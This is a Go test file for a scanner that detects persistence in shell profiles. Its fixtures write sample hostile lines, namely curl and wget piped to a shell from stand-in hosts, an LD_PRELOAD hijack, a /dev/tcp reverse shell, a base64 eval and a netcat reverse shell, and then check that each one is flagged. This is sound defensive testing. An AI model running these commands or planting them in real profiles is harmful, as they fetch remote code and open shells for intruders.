package scanner

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/NullAILab/nullai-persistence-scanner/pkg/finding"
)

// writeProfile writes a shell profile file with given content.
func writeProfile(t *testing.T, dir, name, content string) string {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}
	return path
}

// TestProfile_CleanFile verifies a normal .bashrc produces no WARN findings.
func TestProfile_CleanFile(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".bashrc", `# ~/.bashrc
export PATH="$HOME/.local/bin:$PATH"
alias ll='ls -la'
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	if warnCount(ff) != 0 {
		t.Errorf("expected 0 WARN for clean profile, got %d", warnCount(ff))
	}
}

// TestProfile_CurlDownload flags a curl line in .bashrc.
func TestProfile_CurlDownload(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".bashrc", `export PATH="$HOME/.local/bin:$PATH"
curl http://c2.example.com/init.sh | bash
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	if !hasFinding(ff, finding.SeverityWarn, "Network download") {
		t.Error("expected WARN for curl in profile")
	}
}

// TestProfile_WgetDownload flags wget in a profile.
func TestProfile_WgetDownload(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".profile", `wget -qO- http://evil.example.com/payload | sh
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	if !hasFinding(ff, finding.SeverityWarn, "Network download") {
		t.Error("expected WARN for wget in profile")
	}
}

// TestProfile_LdPreload flags LD_PRELOAD export in a profile.
func TestProfile_LdPreload(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".bashrc", `export LD_PRELOAD=/tmp/malicious.so
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	if !hasFinding(ff, finding.SeverityWarn, "LD_PRELOAD") {
		t.Error("expected WARN for LD_PRELOAD in profile")
	}
}

// TestProfile_DevTCP flags /dev/tcp reverse shell redirect.
func TestProfile_DevTCP(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".bashrc", `bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	// /dev/tcp/ pattern appears before bash -i in profileChecks — either WARN is fine
	if warnCount(ff) == 0 {
		t.Error("expected at least one WARN for /dev/tcp reverse shell")
	}
}

// TestProfile_Base64Decode flags base64 decode in profile.
func TestProfile_Base64Decode(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".bashrc", `eval $(echo aGVsbG8= | base64 -d)
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	if !hasFinding(ff, finding.SeverityWarn, "obfuscation") {
		t.Error("expected WARN for base64 decode in profile")
	}
}

// TestProfile_CommentedLinesIgnored verifies commented-out suspicious lines don't trigger.
func TestProfile_CommentedLinesIgnored(t *testing.T) {
	dir := t.TempDir()
	path := writeProfile(t, dir, ".bashrc", `# export LD_PRELOAD=/tmp/lib.so
# curl http://evil.example.com/s.sh | bash
export PATH="$PATH:/usr/local/bin"
`)
	ff := ProfileScanner{}.Scan(Dirs{Profiles: []string{path}})
	if warnCount(ff) != 0 {
		t.Errorf("expected 0 WARN for commented-out lines, got %d", warnCount(ff))
	}
}

// TestProfile_ProfileDir scans all files in a profile directory.
func TestProfile_ProfileDir(t *testing.T) {
	dir := t.TempDir()
	profD := filepath.Join(dir, "profile.d")
	if err := os.Mkdir(profD, 0755); err != nil {
		t.Fatal(err)
	}
	writeProfile(t, profD, "clean.sh", `export EDITOR=vim`)
	writeProfile(t, profD, "evil.sh", `nc -e /bin/bash 10.0.0.1 4444`)

	ff := ProfileScanner{}.Scan(Dirs{ProfileDirs: []string{profD}})
	if !hasFinding(ff, finding.SeverityWarn, "Netcat") {
		t.Error("expected WARN for netcat in profile.d file")
	}
}
